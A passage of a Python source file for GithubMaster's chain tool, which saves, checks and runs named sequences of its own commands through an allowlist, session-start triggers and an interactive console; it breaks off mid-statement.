"""chainGHM, GithubMaster's buttons (GHM marks a tool that lives in GithubMaster). A chain is a named list of ghm
commands run one after another; a button is a chain with a label. One place makes, keeps, checks and runs them, for
the dashboard's Buttons page, for `ghm` in a terminal, and for a person who never wants to type a command.

    ghm chain list                         every button: its name, label and steps
    ghm chain run <name> [<folder>]        run it on a workspace (default: here); `--json` for the apps
    ghm chain run <name> --all             ... on every workspace this PC tracks, one verdict line each
    ghm chain show <name>                  it as one sentence, which `ghm compile "<that>" --save` turns back into it
    ghm chain save <name> --label "<label>" --step "<ghm words>" [--step ...]    make or replace one of your own
    ghm chain delete <name>                take one of your own away (a starter stays)
    ghm chain on <name> [<folder>]         run it at every session start in that workspace (a trigger)
    ghm chain off <name> [<folder>]        stop that; the workspace's last trigger gone, the start hook is taken out too
    ghm clinic [<folder>] [--only a,b] [--all]   every clinician in one go: one line each, findings below it
    ghm compile "<label>: <step>, then <step>" [--save]    one plain sentence into one checked button; shows it first
    ghm console [<folder>]                 a prompt to stay in: buttons by number, plain phrases, every ghm command
    python <GithubMaster>/loadout/chainGHM.py --selftest

The fence. A step is ghm words whose first word is in CHAINABLE, and nothing else: no shell text, no other program.
The one other program is Deck: `deck` + one word of DECK_STEPS (brief, board, ... log, handoff, note), run by the
`deck` on PATH; its writes (DECK_WRITES) ask a second click like apply. A day loop of buttons: loadout/kits/loom/bridge/bridge.deck/day.chains.txt.
check() refuses anything else when a chain is saved and again each time one is run, so a chains file edited by hand, a
phone on `ghm serve --lan` and the desktop app are all held by the same line. The console is the one wider door: it
is typed at a terminal by someone who already has the computer, so it also reaches LOOSE (the tools ghm has no word
for), the clinicians one by one, and the bench, lab and flow. No page reaches it: it is not in ghmGHM.SERVED, and
`chain console` is not a thing (main() takes only CHAIN_WORDS after `chain`).

A step is told apart three ways (state()): ok; findings, when an examiner (EXAMINERS: doctor, clinic, ready) found
something, which is shown and the chain goes on; stopped, when a step could not run, was refused, crashed (broke():
a line of its output STARTS with one of BROKE), or a step that changes things failed, and nothing after it runs.
Exit code: 0 ok, 1 findings, 2 stopped. A button whose step names {ws} is refused on a folder that is not there.

Your own buttons are kept per PC, in ~/.githubmaster/chains.txt, so each works on every workspace and nothing is
written into one. `{ws}` in a step is the workspace the button is run on. The format, one block per button:

    [morning] Morning check
    doctor {ws}
    usage {ws} --week

Each run leaves one line in ~/.githubmaster/chain-runs.txt (when, the verdict, the button, the workspace): the last
RUNS_KEPT are kept, and a button's card shows its latest. Nothing a step printed is kept.

A step is said in plain words through PHRASES (the one table the page, the console and compile all read), or as its
ghm words. STARTERS come with GithubMaster: they can be copied under a new name, not replaced or deleted.

A trigger runs a button at every session start in one workspace. `chain on` writes one line in
~/.githubmaster/triggers.txt and adds the piece checks/chain/chain.start to the workspace through applyGHM, so the
workspace's own record names it and the doctor, the update and uninstall treat it as any other piece. The piece is one
SessionStart hook, `chainGHM.py --start`: on a fresh start only (not resume, compact or clear) it runs that
workspace's triggers and prints nothing when all is ok; otherwise the button's verdict and at most START_LINES lines
per step, because what a start hook prints is read by the session and paid for. It never fails a session's start,
and it holds one for START_BUDGET seconds at most: a step still running then is left and named. Only a button that
changes nothing can be a trigger: nobody is there to click twice. (Two clinicians keep a told-once note of their own
in the git folder; that is their memory, not a change to the workspace.)
"""

from __future__ import annotations

import argparse
import ast
import difflib
import json
import os
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
from pathlib import Path

LOADOUT = Path(__file__).resolve().parent
WS = "{ws}"
PIECE = "chain.start"     # the piece that is the start hook (checks/chain/chain.start); `chain on` adds it through applyGHM
START_LINES = 6           # lines of one step's output a session start is given (a start hook's output is context)
RUNS_KEPT = 200           # lines of chain-runs.txt: the newest runs on this PC
START_BUDGET = 240        # seconds all of one workspace's start buttons may take together (the hook's own limit is 1800)
STEP_TIMEOUT = 3600       # seconds one step may take with nobody to answer it (ghmGHM.ALONE_TIMEOUT's reason)

CHAINABLE = ("doctor", "clinic", "usage", "ready", "plan", "apply", "update", "deck", "fit", "prune", "pulse", "compare",
             "surface", "rhythm", "bisect")      # the fence: a step's first word
DECK_STEPS = ("brief", "board", "tasks", "recall", "history", "log", "handoff", "note")   # `deck <one of these>` only (#16)
DECK_WRITES = ("log", "handoff", "note")        # deck steps that add to Deck's state: a second click, never a trigger
EXAMINERS = ("doctor", "clinic", "ready")       # these exit 1 when they FOUND something; that is not a failure to run
BROKE = ("Traceback (most recent call last)", "REFUSED:", "STOPPED:")    # a line STARTING so: the examiner itself broke
CHAIN_WORDS = ("list", "run", "show", "save", "delete", "on", "off")                       # what may follow `ghm chain`
WORKSHOP = ("bench", "lab", "flow")             # the console's short names for `ghm run bench|lab|flow`
CLINICIANS = ("acupuncturist", "pharmacist", "optometrist", "physiotherapist", "allergist", "coroner", "somnologist",
              "pulmonologist", "audiologist", "gastroenterologist", "orthopedist", "neurologist", "hospitalist")
# A clinician's plain name: what it checks, for whoever does not know the ward (gastroenterologist = reads never used).
# `ghm clinic --only` takes either name, and `ghm clinic --names` lists them.
PLAIN = {"blocked": "acupuncturist", "deps": "pharmacist", "hard-reads": "optometrist", "hook-speed": "physiotherapist",
         "repeat-errors": "allergist", "last-session": "coroner", "stale-branches": "somnologist", "context-fill": "pulmonologist",
         "hooks-heard": "audiologist", "unused-reads": "gastroenterologist", "waste-map": "orthopedist",
         "compaction": "neurologist", "handoffs": "hospitalist"}
OF = {name: plain for plain, name in PLAIN.items()}
LOOSE = {"merge": "mergeGHM.py", "score": "scoreGHM.py", "skills": "skillsGHM.py", "mirror": "mirrorGHM.py",
         "bless": "blessGHM.py", "rename": "renameGHM.py", "pushcheck": "pushcheckGHM.py", "cloud": "cloudGHM.py"}

# phrase, the ghm words it stands for, what it does in one line. The page lists these; compile and the console read them.
PHRASES = (
    ("check health", ("doctor", WS), "whether this workspace's pieces are present, current and running"),
    ("full checkup", ("clinic", WS), "every clinician: blocked flow, dependencies, eyesight, slow hooks, recurring errors and more"),
    ("what did I spend", ("usage", WS, "--week"), "tokens the workspace's sessions spent, week by week"),
    ("show the last sessions", ("usage", WS), "the last 15 sessions and what each spent"),
    ("list missing programs", ("ready", WS), "the programs the pieces run that are not installed"),
    ("install missing programs", ("ready", WS, "--install-tools"), "installs the programs the pieces run"),
    ("bring the stack up to date", ("apply", WS), "applies the workspace's own stack again, as its update"),
    ("update everything", ("update",), "GithubMaster itself made current, then every tracked workspace"),
    ("add the spark layer", ("apply", WS, "spark"), "the spark stack on top of what is there: rule braces, the goal and rulings kept through compaction"),
    ("read the deck brief", ("deck", "brief"), "Deck's one page: focus, active task, last handoff, open questions"),
    ("show the deck board", ("deck", "board"), "Deck's control panel: projects, tasks, sessions, queue, recent log"),
    ("list unheard pieces", ("prune", "--days", "30"), "installed pieces no session named in 30 days: a proposal list, retires nothing"),
    ("pick the stacks that fit", ("fit", WS), "the stacks that fit this workspace, each with a reason and its measured start bytes"),
    # the repair blocks (workshop/build/recipes/repair-ghm.md): one clinic call per symptom, so one cause shows at a time
    ("check memory and handoffs", ("clinic", WS, "--only", "coroner,hospitalist,somnologist"),
     "why the last session died, whether handoffs were used, work left asleep on branches"),
    ("check token leaks", ("clinic", WS, "--only", "pulmonologist,acupuncturist,optometrist"),
     "where context and usage leak: blocked flow, hot spots, files the agent cannot read whole"),
    ("where the last session leaked", ("pulse", WS), "where the last session spent more than this workspace usually does; reads only"),
    ("what differs from my usual", ("compare", WS, "--baseline", "--brief"),
     "one line when this workspace hands a session something your usual one does not (ghm compare --set-baseline)"),
    ("check the pinned surface", ("surface", WS, "check"), "every pinned command of the repo prints what it did (ghm surface)"),
    ("when is work cheap", ("rhythm", WS), "commits against session tokens by hour of day, the cheapest and dearest hours"),
    ("find the commit that broke it", ("bisect", WS), "the commit that brought the doctor's first fault in, and what it changed"),
)
STARTERS = {
    "morning": ("Morning check", ("check health", "full checkup", "what did I spend")),
    "fix-missing": ("Fix what is missing", ("install missing programs", "bring the stack up to date")),
    "update-all": ("Update everything", ("update everything",)),
    "spark": ("Add the spark layer", ("add the spark layer", "check health")),
    # the daily loop (full-use IDEAS.md #72, #73; Max 2026-12-18 approved switching it on): shipped, so every PC has it
    "day-start": ("Start the day", ("read the deck brief", "check health", "what did I spend")),
    "day-end": ("End the day", ("show the deck board", "what did I spend")),
    "rent-day": ("Rent day", ("list unheard pieces", "pick the stacks that fit", "full checkup")),
    # the repair workflow, triage -> rebuild -> prove -> record (workshop/build/recipes/repair-ghm.md)
    "triage": ("Triage what is broken", ("check health", "full checkup", "what did I spend")),
    "rebuild": ("Rebuild what is missing", ("install missing programs", "bring the stack up to date", "check health")),
    "memory-check": ("Memory and handoffs", ("check memory and handoffs",)),
    "token-check": ("Token leaks", ("check token leaks", "where the last session leaked", "what did I spend")),
    # compare at every session start: `ghm chain on drift <ws>` (after `ghm compare --set-baseline <usual ws>`)
    "drift": ("Drift from my usual", ("what differs from my usual",)),
    "why-broke": ("Why is it broken", ("check health", "find the commit that broke it")),
}
NAME = re.compile(r"[a-z0-9][a-z0-9-]{0,39}")
HEAD = "# Your buttons (ghm chain list). One block per button: [name] Label, then one ghm command per line. {ws} is the\n" \
       "# workspace the button is run on. A step may start only with: " + ", ".join(CHAINABLE) + "\n"


# ---------------------------------------------------------------- the fence, the words

def changes(words: list) -> bool:
    """Whether a step writes anything: it then asks for a second click, and its failure stops the chain."""
    if words[:1] == ["deck"]:
        return words[1:2] != [] and words[1] in DECK_WRITES
    return words[:1] in (["apply"], ["update"]) or any(w.startswith("--") and len(w) > 2 and any(f.startswith(w.partition("=")[0]) for f in ("--install-tools", "--owner")) for w in words)   # argparse takes a flag's start: --own, --install



def check(words: list) -> str:
    """Why a step may not be in a chain; '' when it may."""
    if not words:
        return "a step is empty"
    if words[0] not in CHAINABLE:
        return f"a step may start only with one of: {', '.join(CHAINABLE)} (not {words[0]!r})"
    if any(not isinstance(word, str) or "\n" in word or "\r" in word for word in words):
        return "a step is one line of plain words"
    if words[0] == "deck" and (len(words) < 2 or words[1] not in DECK_STEPS):
        return f"a deck step is deck and one of: {', '.join(DECK_STEPS)}"
    return ""


def split(text: str, windows: bool | None = None) -> list:
    """A typed line as words. On Windows a backslash is part of a path, not an escape: C:\\repos\\app stays whole."""
    windows = sys.platform == "win32" if windows is None else windows
    return shlex.split(text.replace("\\", "/") if windows else text)


def broke(output: str) -> bool:
    """Whether what an examiner printed says it broke, not that it found something. A finding may hold the word
    STOPPED (the doctor's `cloud ... (STOPPED at kits/...)`); only a line that starts with a mark counts."""
    return any(line.startswith(BROKE) for line in output.splitlines())


def typed(words: list) -> str:
    """A step as a person types it: {ws} bare, a word with a space or a quote in it quoted."""
    return " ".join(word if word == WS else shlex.quote(word) for word in words)


def phrase_of(words: list) -> str:
    """The plain phrase for a step, or its ghm words when no phrase says it."""
    return next((phrase for phrase, said, _ in PHRASES if list(said) == list(words)), typed(words))


def words_of(text: str) -> list:
    """A step typed by a person, as ghm words: a phrase from PHRASES, or ghm words with or without a leading `ghm`.
    Refuses what it cannot place, naming the nearest phrase."""
    said = " ".join(text.lower().split()).rstrip(".")
    known = {phrase.lower(): list(words) for phrase, words, _ in PHRASES}
    if said in known:
        return known[said]
    try:
        words = split(text)
    except ValueError as error:
        raise SystemExit(f"REFUSED: {text!r} cannot be read: {error}") from None
    words = words[1:] if words[:1] == ["ghm"] else words
    if not check(words):
        return words
    near = difflib.get_close_matches(said, known, n=1, cutoff=0.5)
    near = [phrase for phrase, _, _ in PHRASES if phrase.lower() in near]
    raise SystemExit(f"REFUSED: {text.strip()!r} is not a step I know." + (f" Did you mean {near[0]!r}?" if near else "")
                     + " The steps: " + "; ".join(phrase for phrase, _, _ in PHRASES))


def slug(label: str) -> str:
    return re.sub(r"[^a-z0-9]+", "-", label.lower()).strip("-")[:40]


# ---------------------------------------------------------------- the buttons kept on this PC

def parse(text: str) -> dict:
    """chains.txt as {name: (label, [words, ...])}. A line it cannot place is refused with its number."""
    found, name = {}, None
    for number, line in enumerate(text.splitlines(), 1):
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        head = re.fullmatch(r"\[([^\]]+)\]\s*(.*)", line)
        if head:
            name = head.group(1)
            if not NAME.fullmatch(name) or name in found:
                raise SystemExit(f"REFUSED: chains.txt line {number}: {name!r} is not a new name of a-z, 0-9 and -")
            found[name] = (head.group(2) or name, [])
            continue
        try:
            words = shlex.split(line)
        except ValueError:
            words = []
        problem = "a step comes before any [name]" if name is None else check(words)
        if problem:
            raise SystemExit(f"REFUSED: chains.txt line {number}: {problem}")
        found[name][1].append(words)
    return found


def own(data: Path) -> dict:
    path = Path(data) / "chains.txt"
    return parse(path.read_text(encoding="utf-8")) if path.is_file() else {}


def every(data: Path) -> dict:
    """The starters, then this PC's own. A name of a starter always means the starter."""
    starters = {name: (label, [words_of(phrase) for phrase in phrases]) for name, (label, phrases) in STARTERS.items()}
    return {**starters, **{name: chain for name, chain in own(data).items() if name not in starters}}


def keep(data: Path, chains: dict) -> None:
    Path(data).mkdir(parents=True, exist_ok=True)
    blocks = [f"\n[{name}] {label}\n" + "".join(typed(words) + "\n" for words in steps) for name, (label, steps) in chains.items()]
    (Path(data) / "chains.txt").write_text(HEAD + "".join(blocks), encoding="utf-8")


def save(data: Path, name: str, label: str, steps: list) -> None:
    """One button of your own, made or replaced. Every step passes the fence first; nothing is written otherwise."""
    if not NAME.fullmatch(name):
        raise SystemExit(f"REFUSED: a button's name is a-z, 0-9 and - (at most 40), not {name!r}")
    if name in STARTERS:
        raise SystemExit(f"REFUSED: {name!r} is a starter. Save your copy under another name.")
    if not steps:
        raise SystemExit("REFUSED: a button needs at least one step")
    for words in steps:
        if check(words):
            raise SystemExit(f"REFUSED: {check(words)}")
    kept = own(data)
    kept[name] = (" ".join(label.split()) or name, steps)
    keep(data, kept)


def delete(data: Path, name: str) -> None:
    kept = own(data)
    if name in STARTERS or name not in kept:
        raise SystemExit(f"REFUSED: {name!r} is {'a starter: it stays' if name in STARTERS else 'not one of your buttons'}")
    del kept[name]
    keep(data, kept)


def ghm_words() -> set:
    """Every word ghm takes, read from ghmGHM's own list of them, so the console cannot fall behind it."""
    return set(re.findall(r"^    ghm ([a-z-]+)", (LOADOUT / "ghmGHM.py").read_text(encoding="utf-8"), re.M))


def triggers(data: Path) -> list:
    """triggers.txt as [(button name, workspace folder)]: one per line, a tab between."""
    path = Path(data) / "triggers.txt"
    lines = path.read_text(encoding="utf-8").splitlines() if path.is_file() else []
    return [(name, Path(folder)) for name, _, folder in (line.partition("\t") for line in lines if line and not line.startswith("#")) if folder]


def set_trigger(data: Path, name: str, folder: Path, on: bool) -> None:
    """One trigger put in or taken out. A button with a step that changes things is refused: see the module's note."""
    if on and str(folder).splitlines() != [str(folder)]:  # one line a trigger, read back by splitlines(): \u2028, \x85,
                                                           # \x0b... cut it as \n does, and the cut path is another workspace.
                                                           # Judged before resolve(), which an ASCII locale cannot encode.
        raise SystemExit(f"REFUSED: a folder with a line break in its name cannot be a trigger: {str(folder)!r}")
    chains, folder = every(data), Path(folder).resolve()
    if on and name not in chains:
        raise SystemExit(f"REFUSED: no button named {name!r}. They are: {', '.join(chains)}")
    if on and any(changes(words) for words in chains[name][1]):
        raise SystemExit(f"REFUSED: {name!r} changes things, and nobody is at a session start to confirm it. "
                         "A trigger takes a button that only looks.")
    kept = [pair for pair in triggers(data) if pair != (name, folder)] + ([(name, folder)] if on else [])
    Path(data).mkdir(parents=True, exist_ok=True)
    text = "# Buttons run at every session start (ghm chain on|off). One per line: <button name><tab><workspace folder>\n"
    (Path(data) / "triggers.txt").write_text(text + "".join(f"{one}\t{where.as_posix()}\n" for one, where in kept), encoding="utf-8")


def described(data: Path) -> dict:
    """What the apps read (ghm api chains): every button, the phrases, and the fence."""
    step = lambda words: {"words": words, "phrase": phrase_of(words), "changes": changes(words)}  # noqa: E731
    ran = last_runs(data)
    return {"chains": [{"name": name, "label": label, "starter": name in STARTERS, "steps": [step(words) for words in steps],
                        "changes": any(changes(words) for words in steps), "sentence": sentence(label, steps),
                        "last": ran.get(name, {}),
                        "starts": [folder.as_posix() for one, folder in triggers(data) if one == name]}
                       for name, (label, steps) in every(data).items()],
            "phrases": [{"phrase": phrase, "words": list(words), "what": what, "changes": changes(list(words))}
                        for phrase, words, what in PHRASES],
            "chainable": list(CHAINABLE)}


# ---------------------------------------------------------------- running

def as_ghm(words: list, limit: float = STEP_TIMEOUT) -> tuple[int, str]:
    """One step run the way a person would type it after `ghm`, with nobody there to answer it. A deck step runs the
    `deck` on PATH, else the Deck inside GHM (vendor/deck); with neither the step is stopped, not skipped."""
    import programsGHM
    deck = programsGHM.command("deck") if words[:1] == ["deck"] else []
    if words[:1] == ["deck"] and not deck:
        return 2, "STOPPED: no deck on PATH, and vendor/deck is missing from this GithubMaster"
    command = [*deck, *words[1:]] if deck else [sys.executable, "-B", str(LOADOUT / "ghmGHM.py"), *words]
    import warmrun
    try:
        done = warmrun.limited(command, max(limit, 0.01), capture_output=True, text=True, encoding="utf-8", errors="replace",
                               stdin=subprocess.DEVNULL)
    except subprocess.TimeoutExpired:
        return 2, f"STOPPED: still running after {round(limit)} seconds, so it was ended"
    return done.returncode, (done.stdout + done.stderr).strip()


def state(words: list, code: int, output: str) -> str:
    """ok, findings or stopped: see the module's note. An examiner that says it broke is stopped, not findings."""
    if code == 0:
        return "ok"
    examined = words[0] in EXAMINERS and not changes(words) and code == 1
    return "findings" if examined and not broke(output) else "stopped"


def run(steps: list, folder: Path, runner=as_ghm) -> list:
    """Each step in order on one workspace, until one is stopped. One dict per step that ran."""
    done = []
    for words in steps:
        placed = [str(folder) if word == WS else word for word in words]
        problem = check(words) or ("" if WS not in words or Path(folder).is_dir() else f"the folder {folder} is not there")
        code, output = (2, "REFUSED: " + problem) if problem else runner(placed)
        done.append({"words": placed, "phrase": phrase_of(words), "code": code, "output": output, "state": state(words, code, output)})
        if done[-1]["state"] == "stopped":
            break
    return done


def tracked(data: Path) -> list:
    """The workspaces this PC knows (ghm list), a folder gone too (its run is then stopped, not skipped): ghmGHM keeps them in workspaces.txt, one a line."""
    path = Path(data) / "workspaces.txt"
    lines = path.read_text(encoding="utf-8").splitlines() if path.is_file() else []
    return [Path(line.strip()) for line in lines if line.strip() and not line.startswith("#")]


def on_each(data: Path, name: str, folders: list, as_json: bool, runner=as_ghm) -> int:
    """One button on each workspace in turn. A stop in one workspace does not stop the next. The worst verdict wins."""
    if not folders:
        raise SystemExit("REFUSED: no workspace is tracked on this PC yet: ghm track <folder>")
    label, steps = every(data)[name]
    if not any(WS in words for words in steps):
        raise SystemExit(f"REFUSED: {name!r} names no workspace, so it is run once, not once per workspace: ghm chain run {name}")
    rows = []
    for folder in folders:
        done = run(steps, folder, runner)
        rows.append({"workspace": folder.as_posix(), "state": verdict(done, steps), "steps": done, "of": len(steps)})
        note_run(data, name, folder, rows[-1]["state"])
        if not as_json:
            print(f"{rows[-1]['state'].upper():<9}{folder}")
            print("".join(f"    {row['phrase']}: {row['state']}\n" for row in done if row["state"] != "ok"), end="")
    worst = max(("ok", "findings", "stopped").index(row["state"]) for row in rows)
    if as_json:
        print(json.dumps({"name": name, "label": label, "state": ("ok", "findings", "stopped")[worst], "workspaces": rows}))
    else:
        print(f"=== {label} on {len(rows)} workspaces: {('OK', 'FINDINGS', 'STOPPED')[worst]}")
    return worst


def verdict(done: list, steps: list) -> str:
    states = [row["state"] for row in done]
    return "stopped" if "stopped" in states or len(done) < len(steps) else "findings" if "findings" in states else "ok"


UNREAD = re.compile(r"\bno (?:Claude Code )?transcripts? found\b|: no manifest\b")     # a clinician's own words for it


def clinic(folder: Path, only: list, show_all: bool, runner=None) -> int:
    """Every clinician on one workspace: `name  clear|findings|unread|broke`, and under it what a finding one printed.
    `unread`: it had nothing to look at (no session of this workspace, no manifest), which is not the same as clear."""
    runner = runner or (lambda name: subprocess.run(
        [sys.executable, "-B", str(LOADOUT / f"{name}GHM.py"), str(folder)], capture_output=True, text=True,
        encoding="utf-8", errors="replace", stdin=subprocess.DEVNULL, timeout=STEP_TIMEOUT))
    only = [PLAIN.get(name, name) for name in only]
    unknown = [name for name in only if name not in CLINICIANS]
    if not Path(folder).is_dir():
        raise SystemExit(f"REFUSED: the folder {folder} is not there")
    if unknown:
        raise SystemExit(f"REFUSED: no clinician named {', '.join(unknown)}. They are: "
                         + ", ".join(f"{plain} ({name})" for plain, name in PLAIN.items()))
    worst, unread = 0, 0
    width = max(map(len, CLINICIANS)) + 2   # the longest name (gastroenterologist) still gets a gap
    for name in only or CLINICIANS:
        done = runner(name)
        text = (done.stdout + done.stderr).strip()
        failed = done.returncode not in (0, 1) or broke(text)
        said = "broke" if failed else "findings" if done.returncode else "unread" if UNREAD.search(text) else "clear"
        unread += said == "unread"
        worst = max(worst, 2 if failed else done.returncode)
        print(f"{name:<{width}}{said:<10}({OF[name]})")
        if text and (said not in ("clear", "unread") or show_all):
            print("".join(f"    {line}\n" for line in text.splitlines()), end="")
    print("CLINIC " + ("CLEAR" if not worst else "FOUND SOMETHING" if worst == 1 else "A CLINICIAN BROKE")
          + (f" ({unread} of {len(only or CLINICIANS)} had nothing to read here: --all says what)" if unread else ""))
    return worst


def start(data: Path, argv: list, runner=as_ghm) -> int:
    """The SessionStart hook: this workspace's triggers, on a fresh start. Silent when every button is ok."""
    try:
        event = {} if sys.stdin is None or sys.stdin.isatty() else json.load(sys.stdin)
    except (ValueError, OSError):
        event = {}
    event = event if isinstance(event, dict) else {}
    if event.get("source", "startup") != "startup":
        return 0
    until = time.monotonic() + START_BUDGET
    timed = (lambda words: as_ghm(words, until - time.monotonic())) if runner is as_ghm else runner
    try:
        folder = Path(next((arg for arg in argv if not arg.startswith("--")), None) or event.get("cwd") or ".").resolve()
        chains = every(data)
        for name in [name for name, where in triggers(data) if where == folder and name in chains]:
            label, steps = chains[name]
            if any(changes(words) for words in steps):       # a button edited after it was made a trigger
                print(f"chainGHM: {label} now changes things, so it was not run at start. ghm chain off {name}")
                continue
            done = run(steps, folder, timed)
            said = verdict(done, steps)
            if said == "ok":
                continue
            print(f"{label}: {said.upper()} (ghm chain run {name} shows all)")
            for row in (row for row in done if row["state"] != "ok"):
                lines = row["output"].splitlines()
                more = [f"    ... {len(lines) - START_LINES} more lines"] if len(lines) > START_LINES else []
                print("\n".join([f"  {row['phrase']}: {row['state']}", *(f"    {line}" for line in lines[:START_LINES]), *more]))
    except (Exception, SystemExit) as error:             # never stops a session from starting
        print(f"chainGHM: could not run this workspace's start buttons: {type(error).__name__}: {error}")
    return 0


def compiled(sentence: str) -> tuple[str, str, list]:
    """`Label: step, then step` as (name, label, steps). Each step is a phrase or ghm words; all pass the fence."""
    label, colon, rest = sentence.partition(":")
    if not colon or not label.strip() or not rest.strip():
        raise SystemExit('REFUSED: say it as  "<label>: <step>, then <step>"  for example  "Morning: check health, then what did I spend"')
    parts = [part.strip() for part in re.split(r"\s*(?:,\s*(?:and\s+)?then\b|\bthen\b|,|;)\s*", rest) if part.strip()]
    return slug(label), " ".join(label.split()), [words_of(part) for part in parts]


def sentence(label: str, steps: list) -> str:
    """A button as the one sentence compiled() reads back into the same button."""
    return f"{label}: " + ", then ".join(phrase_of(words) for words in steps)


def note_run(data: Path, name: str, folder: Path, said: str) -> None:
    """One line for a run that ended: when (UTC), verdict, button, workspace. Only the newest RUNS_KEPT stay."""
    path = Path(data) / "chain-runs.txt"
    kept = path.read_text(encoding="utf-8").splitlines()[-(RUNS_KEPT - 1):] if path.is_file() else []
    Path(data).mkdir(parents=True, exist_ok=True)
    stamp = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    where = re.sub(r"[\t\n\r\x0b\x0c\x1c-\x1e\x85\N{LINE SEPARATOR}\N{PARAGRAPH SEPARATOR}]", " ", Path(folder).as_posix())   # one line, four fields:
                                                                     # every break splitlines() reads, so none forges a run
    path.write_text("".join(line + "\n" for line in [*kept, f"{stamp}\t{said}\t{name}\t{where}"]), encoding="utf-8")


def last_runs(data: Path) -> dict:
    """{button name: {workspace: {"at", "state"}}}: each button's latest run on each workspace."""
    path, found = Path(data) / "chain-runs.txt", {}
    for line in (path.read_text(encoding="utf-8").splitlines() if path.is_file() else []):
        parts = line.split("\t")
        if len(parts) == 4:
            found.setdefault(parts[2], {})[parts[3]] = {"at": parts[0], "state": parts[1]}
    return found


def block(name: str, label: str, steps: list) -> str:
    return f"[{name}] {label}\n" + "".join(f"  {phrase_of(words):<28} ghm {typed(words)}\n" for words in steps)


def attached(words: list) -> tuple[int, str]:
    """A ghm command run at this terminal, so one that asks (ghm init) can be answered and one that stays (ghm serve) shows."""
    return subprocess.run([sys.executable, "-B", str(LOADOUT / "ghmGHM.py"), *words]).returncode, ""


def console(data: Path, folder: Path, lines=None, runner=None) -> int:
    """The prompt. A line is: a button's number or name, a phrase, ghm words, a LOOSE tool or a clinician by name,
    `ws <folder>`, `buttons`, `help`, or `exit`. A line that is none of these is refused with the nearest phrase.
    Nothing typed here is saved."""
    def loose(words: list) -> tuple[int, str]:
        name = LOOSE.get(words[0]) or f"{words[0]}GHM.py"
        return subprocess.run([sys.executable, "-B", str(LOADOUT / name), *words[1:]]).returncode, ""

    def listing() -> str:
        return "".join(f"  {number}  {name:<14}{label}\n" for number, (name, (label, _)) in enumerate(every(data).items(), 1))

    if lines is None:
        try:
            import readline
            known = sorted({*ghm_words(), *LOOSE, *WORKSHOP, *CLINICIANS, *every(data), *(phrase for phrase, _, _ in PHRASES), "buttons", "help", "exit", "ws"})
            readline.set_completer(lambda text, index: ([word for word in known if word.startswith(text)] + [None])[index])
            readline.set_completer_delims("")
            readline.parse_and_bind("tab: complete")
        except ImportError:                      # Windows has no readline: the prompt works, without Tab
            pass
        print(f"GithubMaster console. Workspace: {folder}\n{listing()}Type a number, a name, a phrase or a ghm command. help, exit.")
    def asked():
        """The lines typed, until the input ends (Ctrl+D, Ctrl+Z, a pipe run dry) or Ctrl+C."""
        try:
            while True:
                yield input("ghm> ")
        except (EOFError, KeyboardInterrupt):
            print()

    worst = 0
    for line in (lines if lines is not None else asked()):
        line = line.strip()
        if line in ("exit", "quit"):
            break
        try:
            words = split(line)
            first = (words or [""])[0]
            chains = every(data)
            if not line:
                continue
            if line in ("help", "?"):
                print(listing() + "".join(f"  {phrase:<28}{what}\n" for phrase, _, what in PHRASES)
                      + f"  also: any ghm command; {', '.join((*LOOSE, *WORKSHOP))}; a clinician by name "
                      f"({', '.join(CLINICIANS)}); ws <folder>; buttons; exit")
            elif line == "buttons":
                print(listing(), end="")
            elif first == "ws":
                folder = Path(" ".join(words[1:]) or ".").expanduser().resolve()
                print(f"workspace: {folder}" + ("" if folder.is_dir() else "  (not there yet)"))
            elif line in chains or (line.isdigit() and 0 < int(line) <= len(chains)):
                name = line if line in chains else list(chains)[int(line) - 1]
                done = run(chains[name][1], folder, runner or as_ghm)
                for row in done:
                    print(f"--- {row['phrase']}: {row['state']}\n{row['output']}")
                said = verdict(done, chains[name][1])
                worst = max(worst, ("ok", "findings", "stopped").index(said))
                print(f"=== {chains[name][0]}: {said.upper()}")
            elif first in LOOSE or first in CLINICIANS:
                code, _ = (runner or loose)(words + ([str(folder)] if first in CLINICIANS and len(words) == 1 else []))
                print(f"=== exit {code}")
            else:
                words = words[1:] if words[:1] == ["ghm"] else words
                if not words:
                    raise SystemExit("REFUSED: `ghm` alone says nothing: type a ghm command, or help")
                words = ["run", *words] if words[0] in WORKSHOP else words
                words = words if words[0] in ghm_words() else words_of(line)
                if words[0] == "update" and set(words[1:]) - {"--no-apply"}:       # `update the docs` must not pull and apply everything
                    raise SystemExit(f"REFUSED: {line!r} reads like a sentence; `update` takes only --no-apply (update everything is the phrase)")
                code, output = (runner or attached)([str(folder) if word == WS else word for word in words])
                print(f"{output}\n=== exit {code}".lstrip())
        except SystemExit as refused:
            print(refused)
        except ValueError as error:                  # a quote left open
            print(f"REFUSED: {line!r} cannot be read: {error}")
        except KeyboardInterrupt:                    # Ctrl+C stops what is running, not the console
            print()
    return worst


# ---------------------------------------------------------------- the commands

def chain_run(data: Path, rest: list) -> int:
    """ghm chain run NAME [FOLDER] [--json] [--all]: run a button and print each step and the verdict."""
    ap = argparse.ArgumentParser(prog="ghm chain run")
    ap.add_argument("name")
    ap.add_argument("folder", nargs="?", default=".")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--all", action="store_true", help="every workspace this PC tracks")
    given = ap.parse_args(rest)
    chains = every(data)
    if given.name not in chains:
        raise SystemExit(f"REFUSED: no button named {given.name!r}. They are: {', '.join(chains)}")
    label, steps = chains[given.name]
    if not given.folder.strip():
        raise SystemExit("REFUSED: no workspace was named. Choose one, or track a folder first.")
    if given.all:
        return on_each(data, given.name, tracked(data), given.json)
    done = run(steps, Path(given.folder).resolve())
    said = verdict(done, steps)
    note_run(data, given.name, Path(given.folder).resolve(), said)
    if given.json:
        print(json.dumps({"name": given.name, "label": label, "state": said, "steps": done, "of": len(steps)}))
    else:
        for row in done:
            print(f"--- {row['phrase']}: {row['state']}\n{row['output']}")
        print(f"=== {label}: {said.upper()}" + (f" at step {len(done)} of {len(steps)}" if said == "stopped" else ""))
    return ("ok", "findings", "stopped").index(said)


def chain_switch(data: Path, word: str, rest: list) -> int:
    """ghm chain on|off NAME [FOLDER]: run a button at every session start in a folder, or stop."""
    folder = Path(rest[1] if len(rest) > 1 else ".").resolve()
    if not folder.is_dir() or (len(rest) > 1 and not rest[1].strip()):
        raise SystemExit(f"REFUSED: the folder {folder} is not there, or no workspace was named")
    if word == "on":
        set_trigger(data, rest[0], folder, True)         # refused here before the workspace is touched
        code = subprocess.run([sys.executable, "-B", str(LOADOUT / "applyGHM.py"), str(folder), "--with", PIECE],
